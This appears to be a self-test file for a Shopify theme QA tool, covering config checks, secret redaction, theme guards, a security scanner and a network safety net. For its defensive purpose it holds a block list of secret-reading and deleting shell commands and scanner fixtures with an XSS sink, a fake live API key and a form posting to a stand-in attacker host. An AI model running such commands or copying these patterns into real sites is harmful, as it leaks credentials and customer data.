// Self-tests for the QA engine: run with `npm run selftest` (node:test, no network).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { validate, DEFAULTS } from '../lib/config.js';
import { redact, registerSecret, mask } from '../lib/redact.js';
import { normaliseThemes, parseJsonOutput } from '../lib/shopify-cli.js';
import { evaluateGuard } from '../guard-theme.js';
import { check as checkBash } from '../hooks/guard-bash.js';
import { check as checkFile } from '../hooks/guard-files.js';
import { scanTheme } from '../security-scan.js';
import { reviewTheme } from '../code-review.js';
import { finding, mergeFindings, areaScore } from '../lib/findings.js';
import { parseArgs } from '../lib/args.js';

// Fake secrets built at runtime so this file never trips the repo secret scan.
const FAKE_SHOPIFY = 'shp' + 'at_' + 'a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6';
const FAKE_STRIPE = 'sk' + '_live_' + 'abcdefghijklmnop1234';

const base = (over = {}) => ({ ...DEFAULTS, name: 'X', domain: 'x-store.myshopify.com', preview_theme_id: 123456789, token_env: 'X_TOKEN', ...over });

test('config: valid config passes', () => {
  assert.deepEqual(validate(base()).errors, []);
});

test('config: rejects secret values, bad env names, full_bogus on non-dev store', () => {
  assert.ok(validate(base({ token_env: FAKE_SHOPIFY })).errors.some((e) => /ENV VAR NAME|secret/.test(e)));
  assert.ok(validate(base({ figma_url: FAKE_SHOPIFY })).errors.some((e) => /secret/.test(e)));
  assert.ok(validate(base({ checkout_mode: 'full_bogus' })).errors.some((e) => /dev_store/.test(e)));
  assert.deepEqual(validate(base({ checkout_mode: 'full_bogus', dev_store: true })).errors, []);
  assert.ok(validate(base({ domain: 'www.client.com' })).errors.length);
  assert.ok(validate(base({ preview_theme_id: 'abc' })).errors.length);
});

test('config: static scopes do not need domain or theme id', () => {
  const c = { ...DEFAULTS, name: 'X' };
  assert.deepEqual(validate(c, ['code', 'security']).errors, []);
  assert.ok(validate(c, ['functional']).errors.length >= 2);
});

test('redact: masks token patterns, registered values and storefront cookie', () => {
  registerSecret('hunter2-store-password');
  const out = redact(`token ${FAKE_SHOPIFY} key ${FAKE_STRIPE} pw hunter2-store-password cookie storefront_digest=abc123`);
  assert.ok(!out.includes(FAKE_SHOPIFY));
  assert.ok(!out.includes(FAKE_STRIPE));
  assert.ok(!out.includes('hunter2-store-password'));
  assert.ok(out.includes('storefront_digest=[masked]'));
  assert.equal(mask(FAKE_SHOPIFY), 'shpat_…[masked]');
});

test('guard: blocks live theme, unknown theme, unknown role; allows unpublished', () => {
  const themes = normaliseThemes([
    { id: 111111111, name: 'Live', role: 'live' },
    { id: 'gid://shopify/OnlineStoreTheme/222222222', name: 'Preview', role: 'unpublished' },
    { id: 333333333, name: 'Main', role: 'MAIN' },
    { id: 444444444, name: 'NoRole' },
  ]);
  assert.equal(evaluateGuard(themes, '111111111').code, 2);
  assert.equal(evaluateGuard(themes, '333333333').code, 2);
  assert.equal(evaluateGuard(themes, '222222222').code, 0);
  assert.equal(evaluateGuard(themes, '555555555').code, 3);
  assert.equal(evaluateGuard(themes, '444444444').code, 1);
});

test('cli: parses JSON after a banner', () => {
  assert.deepEqual(parseJsonOutput('Some banner\n[{"id":1}]'), [{ id: 1 }]);
});

test('hook (bash): blocks live writes, deletes, secret reads; allows safe commands', () => {
  const blocked = [
    'shopify theme publish --theme 123',
    'shopify theme push --theme 123',
    'shopify theme push --live',
    'shopify theme delete -t 1',
    'shopify theme check -a',
    'cat .env',
    'grep TOKEN .env',
    'printenv',
    'env | grep X',
    'echo $CLIENT_X_THEME_TOKEN',
    'rm -rf work/client-x/123/sections/header.liquid',
    'git add -A',
    'node scripts/safe-push.js --store x --theme 1 --live',
  ];
  for (const c of blocked) assert.ok(checkBash(c), `should block: ${c}`);
  const allowed = [
    'npm run qa -- --store x',
    'node scripts/guard-theme.js 123456789 --store x',
    'shopify theme list --json',
    'shopify theme check --path ../theme --output json',
    'cat .env.example',
    'node scripts/safe-push.js --store x --theme 123456789 --only sections/a.liquid',
    'git add scripts/run-qa.js',
    'rm -rf results/x/old-run',
  ];
  for (const c of allowed) assert.equal(checkBash(c), null, `should allow: ${c}`);
});

test('hook (files): .env, settings_data, theme files outside duplicates, secrets in content', () => {
  assert.ok(checkFile('Read', { file_path: '/repo/.env' }));
  assert.equal(checkFile('Read', { file_path: '/repo/.env.example' }), null);
  assert.ok(checkFile('Edit', { file_path: '/x/work/s/1/config/settings_data.json', new_string: 'a' }));
  assert.ok(checkFile('Edit', { file_path: '/media/client-theme/sections/header.liquid', new_string: 'a' }));
  assert.ok(checkFile('Write', { file_path: '/tmp/notes.md', content: `token ${FAKE_SHOPIFY}` }));
  assert.equal(checkFile('Write', { file_path: '/tmp/notes.md', content: 'hello' }), null);
});

function fixtureTheme(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'qa-theme-'));
  for (const [rel, text] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
    fs.writeFileSync(path.join(dir, rel), text);
  }
  return dir;
}

test('security scan: finds real issues, ignores safe Dawn patterns', () => {
  const dir = fixtureTheme({
    'snippets/bad.liquid': [
      '<p>{{ search.terms }}</p>',
      `<script>var key = "${FAKE_STRIPE}";</script>`,
      '<script>var q = "{{ search.terms }}"; var id = {{ product.id }}; var url = "{{ routes.cart_url }}";</script>',
      '<a href="https://x.com" target="_blank">x</a>',
      '<img src="http://cdn.example.org/a.png">',
      '<form action="https://evil.example.net/collect" method="post"></form>',
    ].join('\n'),
    'snippets/good.liquid': '<p>{{ search.terms | escape }}</p><script>var q = {{ search.terms | json }};</script><a href="/" target="_blank" rel="noopener">x</a>',
    'assets/app.js': "const p = new URLSearchParams(location.search);\nel.innerHTML = p.get('q');\nconsole.log(customer.email);",
    'assets/jquery.js': '/*! jQuery v3.4.1 | (c) JS Foundation */',
    'snippets/okendo-widget.liquid': '<div></div>',
  });
  const f = scanTheme(dir, { apps: [] });
  const checks = (file) => f.filter((x) => x.file === file).map((x) => x.check);
  const bad = checks('snippets/bad.liquid');
  for (const c of ['B1-secret', 'B3-unescaped-output', 'B4-liquid-in-script', 'B11-noopener', 'B10-mixed-content', 'B14-external-form']) assert.ok(bad.includes(c), `missing ${c}`);
  assert.equal(f.filter((x) => x.file === 'snippets/bad.liquid' && x.check === 'B4-liquid-in-script').length, 1, 'only search.terms in script, not product.id / routes');
  assert.deepEqual(checks('snippets/good.liquid'), []);
  assert.ok(checks('assets/app.js').includes('B5-unsafe-js'));
  assert.ok(checks('assets/app.js').includes('B12-personal-data'));
  assert.ok(checks('assets/jquery.js').includes('B16-vulnerable-lib'));
  assert.ok(f.some((x) => x.check === 'B9-leftover-app-code'));
  assert.ok(!JSON.stringify(f).includes(FAKE_STRIPE), 'secret value must be masked in findings');
});

test('code review: size, include, img, script, icon button', () => {
  const dir = fixtureTheme({
    'sections/big.liquid': Array(320).fill('<div></div>').join('\n') + "\n{% include 'x' %}\n<img src=\"a.png\">\n<script src=\"{{ 'a.js' | asset_url }}\"></script>\n<button><svg></svg></button>",
    'assets/ok.js': 'export const a = 1;',
  });
  const f = reviewTheme(dir);
  const c = f.map((x) => x.check);
  for (const k of ['size-limit', 'liquid-include', 'img-dimensions', 'img-alt', 'script-blocking', 'a11y-icon-button']) assert.ok(c.includes(k), `missing ${k}`);
  assert.equal(f.filter((x) => x.file === 'assets/ok.js').length, 0);
});

test('findings: merge duplicates across pages, distinct-type scoring', () => {
  const a = finding({ source: 'playwright', check: 'G-x', area: 'functional', severity: 'medium', title: 'Thing broke 3 times', page: '/a', device: 'mobile' });
  const b = finding({ source: 'playwright', check: 'G-x', area: 'functional', severity: 'high', title: 'Thing broke 5 times', page: '/b', device: 'desktop' });
  const m = mergeFindings([a, b]);
  assert.equal(m.length, 1);
  assert.equal(m[0].severity, 'high');
  assert.deepEqual(m[0].pages, ['/a', '/b']);
  assert.equal(areaScore([a, a, a]), 96);
  assert.equal(areaScore([{ ...a, category: 'content' }]), 100);
});

test('args: key=value, --flag value, --flag', () => {
  assert.deepEqual(parseArgs(['pos', 'store=x', '--scope', 'a11y', '--yes']), { _: ['pos'], store: 'x', scope: 'a11y', yes: true });
});

test('speed budgets: fail on core template = High, over target = Medium', async () => {
  const { budgetFindings } = await import('../lighthouse.js');
  const b = JSON.parse(fs.readFileSync(new URL('../../budgets/default.json', import.meta.url), 'utf8'));
  const m = { performance: 45, lcp_ms: 3000, tbt_ms: 100, cls: 0.05, total_bytes: 1e6, theme_js_bytes: 250 * 1024, theme_css_bytes: 10, lcp_element: null, lcp_breakdown: [], long_tasks: [], layout_shifts: [], third_parties: [] };
  const f = budgetFindings({ template: 'home', median: m }, b, '/', 'mobile');
  const by = Object.fromEntries(f.map((x) => [x.check, x.severity]));
  assert.equal(by['LH-performance'], 'high');
  assert.equal(by['LH-lcp_ms'], 'medium');
  assert.equal(by['LH-theme_js_bytes'], 'high');
  assert.equal(by['LH-tbt_ms'], undefined);
  const blog = budgetFindings({ template: 'blog_article', median: m }, b, '/blogs/x', 'mobile');
  assert.equal(blog.find((x) => x.check === 'LH-performance').severity, 'medium');
});

test('storefront mode: config rules', () => {
  const sf = (over = {}) => ({ ...DEFAULTS, name: 'X', access: 'storefront', domain: 'www.client.com', ...over });
  assert.deepEqual(validate(sf({ preview_theme_id: 123456789 })).errors, [], 'custom domain + preview ok');
  assert.ok(validate(sf()).errors.some((e) => /audit_live/.test(e)), 'live needs audit_live');
  assert.deepEqual(validate(sf({ audit_live: true })).errors, []);
  assert.ok(validate(sf({ audit_live: true, checkout_mode: 'full_bogus', dev_store: true })).errors.some((e) => /storefront/.test(e)));
  assert.ok(validate({ ...DEFAULTS, name: 'X', domain: 'www.client.com', preview_theme_id: 123456789 }).errors.length, 'admin mode still needs myshopify domain');
});

test('storefront guard: preview, wrong theme, live with/without audit_live, not Shopify', async () => {
  const { evaluateStorefront } = await import('../lib/storefront-guard.js');
  const prev = { id: 123456789, name: 'P', role: 'unpublished' };
  const live = { id: 999999999, name: 'L', role: 'main' };
  assert.equal(evaluateStorefront(prev, { preview_theme_id: '123456789' }).target, 'preview');
  assert.equal(evaluateStorefront(live, { preview_theme_id: '123456789' }).code, 3);
  assert.equal(evaluateStorefront(live, { preview_theme_id: '999999999' }).code, 2);
  assert.equal(evaluateStorefront(live, { preview_theme_id: '999999999', audit_live: true }).target, 'live');
  assert.equal(evaluateStorefront(live, {}).code, 2);
  assert.equal(evaluateStorefront(live, { audit_live: true }).target, 'live');
  assert.equal(evaluateStorefront(null, { audit_live: true }).code, 1);
});

test('tracking beacons are recognised, normal assets are not', async () => {
  const { isBeacon } = await import('../lib/tracking.js');
  for (const u of ['https://x.myshopify.com/.well-known/shopify/monorail/unstable/produce_batch', 'https://www.google-analytics.com/g/collect?v=2&en=page_view', 'https://www.facebook.com/tr/?id=1&ev=PageView', 'https://x.com/api/collect']) assert.ok(isBeacon(u), u);
  for (const u of ['https://www.googletagmanager.com/gtag/js?id=G-1', 'https://connect.facebook.net/en_US/fbevents.js', 'https://x.com/cdn/shop/t/1/assets/global.js', 'https://x.com/cart/add.js']) assert.ok(!isBeacon(u), u);
});

test('safety net: blocks writes on non-dev stores, allows cart/search/reads', async () => {
  const { safetyDecision, storeHosts } = await import('../../tests/support/safety.js');
  const cfg = { domain: 'shop-x.myshopify.com', public_domain: 'www.shop-x.com' };
  const hosts = storeHosts(cfg, 'https://shop-x.myshopify.com');
  const run = (method, url, postData = null, over = {}) => safetyDecision({ url, method, postData, cfg, isDevStore: false, hosts, ...over }).action;
  // Blocked: third-party email signup, contact form, Storefront API mutation, account writes, unknown store writes
  assert.equal(run('POST', 'https://a.klaviyo.com/client/subscriptions/?company_id=X'), 'block');
  assert.equal(run('POST', 'https://manage.kmail-lists.com/ajax/subscriptions/subscribe'), 'block');
  assert.equal(run('POST', 'https://judge.me/api/v1/reviews'), 'block');
  assert.equal(run('POST', 'https://api.omnisend.com/v3/forms/submit'), 'block');
  assert.equal(run('POST', 'https://www.shop-x.com/contact'), 'block');
  assert.equal(run('POST', 'https://www.shop-x.com/contact#ContactFooter'), 'block');
  assert.equal(run('POST', 'https://www.shop-x.com/api/2025-01/graphql.json', '{"query":"mutation { customerCreate(input:{}) { customer { id } } }"}'), 'block');
  assert.equal(run('POST', 'https://www.shop-x.com/account/login'), 'block');
  assert.equal(run('POST', 'https://www.shop-x.com/account/addresses/12345'), 'block');
  assert.equal(run('POST', 'https://www.shop-x.com/localization'), 'block');
  assert.equal(run('POST', 'https://www.shop-x.com/apps/some-proxy/write'), 'block');
  assert.equal(run('POST', 'https://shop-x.myshopify.com/checkouts/cn/abc'), 'block');
  assert.equal(run('GET', 'https://checkout.pci.shopifyinc.com/build/x.js'), 'block');
  // Allowed: cart writes (also market-prefixed), search, password, GraphQL queries, reads, third-party page-load traffic
  for (const p of ['/cart/add.js', '/cart/change.js', '/cart/update.js', '/cart/clear.js', '/cart/add', '/cart', '/en-ca/cart/add.js', '/search/suggest.json', '/password']) assert.equal(run('POST', `https://www.shop-x.com${p}`), 'continue', p);
  assert.equal(run('POST', 'https://www.shop-x.com/api/2025-01/graphql.json', '{"query":"query { shop { name } }"}'), 'continue');
  assert.equal(run('GET', 'https://www.shop-x.com/account/login'), 'continue');
  assert.equal(run('GET', 'https://a.klaviyo.com/forms/api/v7/full-forms?company_id=X'), 'continue');
  assert.equal(run('POST', 'https://x.algolia.net/1/indexes/*/queries'), 'continue');
  // Beacons aborted unless allowed; dev stores skip the write rules
  assert.equal(run('POST', 'https://www.shop-x.com/api/collect'), 'beacon');
  assert.equal(run('POST', 'https://www.shop-x.com/api/collect', null, { cfg: { ...cfg, tracking_beacons: 'allow' } }), 'continue');
  assert.equal(run('POST', 'https://www.shop-x.com/contact', null, { isDevStore: true }), 'continue');
});
